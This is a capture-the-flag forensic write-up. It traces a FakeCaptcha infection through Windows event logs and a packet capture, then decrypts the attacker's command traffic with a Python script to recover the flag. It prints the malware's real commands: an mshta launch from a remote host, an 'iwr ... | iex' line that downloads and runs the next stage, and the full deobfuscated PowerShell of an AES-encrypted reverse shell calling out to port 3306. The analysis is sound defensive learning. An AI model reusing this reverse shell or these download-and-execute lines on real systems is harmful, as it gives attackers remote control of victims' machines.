**Category:** Forensic  
**Author:** H4NN1B4L  
**Solves:** 10  
## Challenge description

Oh no! One of our pizza bakers has fallen for a FakeCaptcha, and now the pizzeria is asked to pay ransom. The hackers claim to have exfiltrated very sensitive and secret data and are threatening to publicise it, however we are not certain we should believe them. Luckily the SOK (Sauce Operations and Kneeding) team has set-up event and packet logging. Can you figure out if and what data was exfiltrated?

> **WARNING:** This challenge contains actual malware.  
> To solve it, you do **not** need to run any samples on a real system.  
> Running any scripts or commands from this challenge without proper isolation could infect your machine.

---
## Solve Walkthrough

We are provided with two files:

- `capture.pcap` – a packet capture containing network traffic related to the incident  
- `security.evtx` – Windows Security Event Logs collected from the victim machine  

### security.evtx

Since `.evtx` files are native Windows event logs, my first step was to perform log analysis to understand what happened on the Windows machine before looking into the network traffic. For this, I used **[Chainsaw](https://github.com/WithSecureLabs/chainsaw)**, a forensic tool that can analyze EVTX files using Sigma rules to automatically detect suspicious activity.

```bash
chainsaw hunt -s ~/sigma/ \
  --mapping mappings/sigma-event-logs-all.yml \
  security.evtx
```

This command outputs 3 hits of the same log entry at different timestamps. The specific log entry is detailed in the figure below:

![chainsaw_out.png](./images/chainsaw_out.png)

The log captures the exact command executed by the user "mario" falling for the FakeCaptcha, revealing the specific command responsible for the malware infection:

```powershell
"C:\WINDOWS\system32\WindowsPowerShell\v1.0\PowerShell.exe" mshta.exe http://oss-ap-southeast-1.aliyuncs.com/video.mp4 # ''✅ I am not a risotto - reCAPTCHA Verification ID: 2165'
```
From this command, it is clear that the malware is downloaded as `video.mp4` from the remote host `oss-ap-southeast-1.aliyuncs.com`.

---

### capture.pcap

Now that we know the hostname, we can filter the network traffic for HTTP packets containing that specific host using **[Wireshark](https://www.wireshark.org/)**.

Using the filter `http.host contains "aliyuncs.com"`, we obtain the following results:

![wireshark_filter.png](./images/wire_host.png)

As shown in the figure above, we find **4 HTTP requests**:
* 3 requests for `video.mp4` (which makes sense, as it aligns with the 3 identical log hits in the `.evtx` file).
* 1 request to the same host but a different endpoint: `/api/v2/data/get`.

This additional request suggests a potential second stage of the malware exploit. To analyze the malware and this second payload, I decided to export them as HTTP objects.

However, while looking at the export window, I noticed a third suspicious host named `totally-not-malicious.xyz:8000`. Given the suspicious name, I decided to export that object as well for analysis.

![wireshark_export.png](./images/wire_export.png)

We now have three files to analyze:
1.  **malware.bin** (originally `video.mp4`)
2.  **stage2.bin** (the `/api/v2/data/get` payload)
3.  **notmalicious.bin** (the object from `totally-not-malicious.xyz`)
---
### notmalicious.bin

Since I was curious about the third suspicious host found in the network traffic, I decided to prioritize analyzing the object exported from it to understand if it was related to the attack.

Reading the content of the file makes it immediately obvious what we are dealing with, as shown in the figure below:

![notmalicious.bin](./images/rickroll.png)

For those who might not recognize it immediately, the link (https://www.youtube.com/watch?v=E4WlUXrJgy4) at the bottom of the file provides all the necessary context regarding this mysterious payload.
With that being said, we can continue analyzing the other files (shoutout to the author of this challenge, you got me).

---

### malware.bin
As soon as we open this file, we can tell that it is indeed not a video, but the actual malware script. Specifically, it is an **HTA (HTML Application)** file containing obfuscated JavaScript that attempts to execute via `eval(uZu)`, where `uZu` contains the deobfuscated payload.

Here is a snippet of the file content:

```html
<html>
<head>
<HTA:APPLICATION CAPTION="no" WINDOWSTATE="minimize" SHOWINTASKBAR="no" />
<script language="JavaScript">
var qya=73;
var GKh=75;
var Ecz=46;
// ... (hundreds of variable declarations) ...
var uZu = String.fromCharCode(wyp, pLd, roq.....); // deobfuscate the code using those variables

eval(uZu);
window.close();
</script>
</head>
</html>
```
To safely deobfuscate the code, I ran the script on [Try It Online](https://tio.run/#) (TIO), replacing the dangerous eval() function with console.log() to print the payload instead.

![Output First Deobfuscation](./images/output_firstDeob.png)

As seen in the output above, the "deobfuscated" code reveals a new script that is still obfuscated. 

To reveal the actual payload, we can simply re-run this second script in TIO, and print the variables `KbX` and `YmD`.

![Output Second Deobfuscation](./images/output_secondDeob.png)

The output reveals that the malware creates an instance of `WScript.Shell` and attempts to run a PowerShell command that is Base64 encoded.

```powershell
powershell -e "aQB3AHIAIABoAHQAdABwADoALwAvAG8AcwBzAC0AYQBwAC0AcwBvAHUAdABoAGUAYQBzAHQALQAxAC4AYQBsAGkAeQB1AG4AYwBzAC4AYwBvAG0ALwBhAHAAaQAvAHYAMgAvAGQAYQB0AGEALwBnAGUAdAAgAHwAIABpAGUAeAA="
```

Using **[CyberChef](https://gchq.github.io/CyberChef/)**, we can decode this payload by first decoding **From Base64** and then decoding the result as **UTF-16LE** (the standard encoding for Windows PowerShell commands).

This reveals the actual command the malware tries to execute:

```powershell
iwr http://oss-ap-southeast-1.aliyuncs.com/api/v2/data/get | iex
```
Essentially, this command downloads the second stage of the attack (our file `stage2.bin`) from the `/api/v2/data/get` endpoint (which matches the second endpoint we saw in the Wireshark capture) and executes it directly in memory.

---

### stage2.bin

Now let's examine the content that the malware executes as a PowerShell command after downloading it. Reading the file `stage2.bin`, we can observe that it is a PowerShell script executing what appears to be another obfuscated payload.

```powershell
$t0='JOOOOIEX'.replace('JOOOO','');sal GG $t0;
$iy="BOAEIAMwBPAE0AUAAgAD0AIABbAEMAbwBuAHYAZQByAHQAXQA6ADoARgBy..."
$ytr="FFJDDA".replace('FF','').replace('DD','')
$iu=$ytr+$iy
$obj =@($iu)
$SSD=[system.Convert].GetMethod("FromBase64String")
$hgh=[System.Text.Encoding]::Unicode.GetString($SSD.Invoke($null,$obj))

GG $hgh;

Set-Clipboard -Value "   ";
exit;
```
The script creates the alias `GG` that stands for `IEX` (command to execute code in memory) and then runs `GG $hgh;`, with `$hgh` being the deobfuscated payload.

As done previously, we can run the same command and print the output on TIO by replacing the execution command (`GG $hgh`) with a print (`Write-Output $hgh`).

Doing so allows us to see the core malware script:

```powershell
$NB3OMP = [Convert]::FromBase64String("TkYTHYeCde7Zs2PtLfnMZg==")
$P8ISUHte = [Convert]::FromBase64String("9d0UkOcVWX7SdKDJyas5zQ==")

$YrZ2k = (-join('h4nn1','b4l.co','m'))
$VqSw = [SYstEm.nEt.DnS]::gethoStadDReSSES($YRZ2K)[0].ipaDdREssTOstRiNG

$GKWELVHX = 3306
$Bvzc = &((-join('NEW','-o','BJec'))+'t') net.SoCkEts.TcpClIeNt($vQsW, $gkWELvhx);
 
$eZhm9d72 = $bVZC.gEtsTReAm(); 

function ODAFFsa {
    param ( [BytE[]]$Sx7Bq )
    $FjoKGmo = [SeCuRity.cRYPTOGRaPhY.SYMmETricaLGORIThm]::crEATe(('A'+'esMa'+'n'+'aged'))
    $BJRJP6 = $FJokgmO.CREAteEnCryPtOR($nb3omP, $p8iSuHte)
    $MzaoAz = NeW-OBJEct -tyPeNAmE IO.MEmORyStreaM
    $WH72X = nEW-ObJect -TYPenamE sEcURIty.crYpToGrAPhy.cryPtoSTReAm -aRgUmeNtLisT @( $mzAOaz, $bjRJP6, (-join('W','ri','t','e')) )
    $WH72X.WrITE($Sx7bq, 0, $sX7bQ.lEnGth)
    $wH72x.ClOSe()
    return $MzaoAz.tOaRraY()
}

function andVSdaF {
    param ( [ByTe[]]$Sx7bQ )
    $fjOkgmO = [Security.cryptogRApHy.sYmMeTRicALgORItHm]::cREaTE(('A'+'esM'+'anag'+'ed'))
    $o9iT = $fjoKgMo.CrEatedecRYptor($nb3OMP, $P8iSuhTe)
    $BBA5Cs = &((-join('nEW-','oBJE'))+'CT') -tYPEnaME IO.MEMOryStREAM  -arGUmEnTliSt @(, $sX7bQ)
    $kr4tPx = &((-join('n','Ew-O','B','J'))+(-join('Ec','t'))) -tyPenAMe SECurity.CRYpToGRaPHy.CRyPtOsTreaM -ArGUmEntLISt @( $BBa5cs, $O9IT, (-join('Re','a','d')) )
    $G2b1 = &((-join('nE','w-o'))+('b'+'jEC'+'T')) -TyPeNaME ByTe[] -aRguMENTList $SX7bQ.LenGth
    $IDYsX2 = $kR4TpX.ReaD($G2b1, 0, $G2b1.LEngTH)
    $DsBLo = [tEXT.encOdinG]::utf8.GEtSTRiNG($G2B1, 0, $IDYSx2)
    return $DSBlO
}

$i4uAT = &('N'+(-join('EW-','o','b','JEC','t'))) SyStem.BytE[] 1024;
while ($BvZc.coNneCTED) {
    while ($ezhM9D72.DaTaAvAILAbLe) { 
        $vWJ8M = $Ezhm9d72.READ($i4uaT, 0, $I4UAT.Length); 
        $bS45 = ANdVSDAF($I4uAT[0..($vwj8M - 1)])
    }; 
    if ($BVzC.COnNECtEd -and $bS45.LENGth -gt 1) { 
        $ACyZDUt = try {
            inv`oKe-expreSsiON ($Bs45) 2>&1 
        } catch { $_ };
        $cGtKt = Odaffsa([SYsTEM.Text.eNcodINg]::Utf8.gEtByTEs($AcYZDuT));
        $Aff8a = [System.BitConverter]::GetBytes($cGtKt.Length)
        $Ezhm9d72.Write($($Aff8a;$cGtKt),0,$cGtKt.length+4);
        $bs45 = $nUlL 
    } 
};
$BVZC.cloSE(); 
$Ezhm9d72.cLosE();
```

The script essentially behaves as an encrypted reverse shell. It establishes a connection to the domain `h4nn1b4l.com` on port `3306`.

It utilizes AES for both encryption and decryption, using the variables `$NB3OMP` (Key) and `$P8ISUHte` (IV) found at the top of the script. Since the script initializes the `.NET` `AesManaged` class without explicitly specifying parameters, we can determine that it uses the default configuration: **AES-CBC mode with PKCS7 padding**.

Finally, it enters a while loop where it continuously listens for incoming encrypted commands from the server, decrypts them, executes them, and sends the encrypted output back.

This implies that now that we have the AES credentials, we can decrypt the conversations that took place between the infected device and the server using a simple Python script to find exactly what data was exfiltrated.

---

### Solve Script

Using the following Python script, we can search the `capture.pcap` file for all conversations that occurred on port 3306 between the victim and the server. The script extracts the TCP payloads and decrypts them via AES using the Key and IV found in the malware script.

```python
import struct
import base64
from scapy.all import *
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

PCAP_FILE = 'capture.pcap'

# Credentials extracted from the PowerShell script
KEY_B64 = "TkYTHYeCde7Zs2PtLfnMZg=="
IV_B64  = "9d0UkOcVWX7SdKDJyas5zQ=="

# Port used by the malware 
C2_PORT = 3306

def decrypt_aes(data):
    try:
        key = base64.b64decode(KEY_B64)
        iv  = base64.b64decode(IV_B64)
        
        cipher = AES.new(key, AES.MODE_CBC, iv)
        decrypted_data = unpad(cipher.decrypt(data), AES.block_size)
    
        return decrypted_data.decode('utf-8', errors='ignore')
    except Exception as e:
        return None

def analyze_pcap(pcap_path):
    print(f"[*] Analyzing {pcap_path}...")
    try:
        packets = rdpcap(pcap_path)
    except Exception as e:
        print(f"[!] Error loading PCAP: {e}")
        return

    for pkt in packets:
        if TCP in pkt and Raw in pkt:
            payload = pkt[Raw].load
            
            # Traffic FROM Server TO Victim
            if pkt[TCP].sport == C2_PORT:
                decrypted = decrypt_aes(payload)
                if decrypted:
                    print(f"\n[SERVER -> VICTIM] (Command):")
                    print(f"Content: {decrypted}")

            # Traffic FROM Victim TO Server 
            # The victim sends [4 bytes length header] + [Encrypted Data]
            elif pkt[TCP].dport == C2_PORT:
                if len(payload) > 4:
                    # Unpack first 4 bytes as Little Endian Integer (Length Header)
                    data_len = struct.unpack('<I', payload[:4])[0]
                    encrypted_part = payload[4:]
                    
             
                    decrypted = decrypt_aes(encrypted_part)
                    if decrypted:
                        print(f"\n[VICTIM -> SERVER] (Output):")
                        print(f"Content: {decrypted}")

if __name__ == "__main__":
    analyze_pcap(PCAP_FILE)

```

In the output (image below), we obtain the plaintext conversations exchanged between the attacker and the victim. Among the commands and results, we can finally find the flag:

![final output](./images/final_output.png)

```text
TUDCTF{i_5h0u1D_N0t_B1iNd1y_tru5t_Pa5tE5}
```

---
## Final Consideration

I solved this challenge after the competition had ended, I really had fun while solving it. 
This challenge taught me how to approach malware challenges and also it was really cool seeing how a real malware behaves (even if it was not so cool being Rick Rolled).

Congratulations to the Author!